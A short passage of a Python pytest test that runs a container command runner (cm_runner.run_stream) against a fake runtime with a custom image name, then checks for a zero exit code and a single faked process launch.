    _install_fake_runtime(monkeypatch)

    result = cm_runner.run_stream("someoneelse/custom:1", ["inspec"], tmp_path, {}, 5, None)

    assert result["exit_code"] == 0
    assert len(FakePopen.instances) == 1
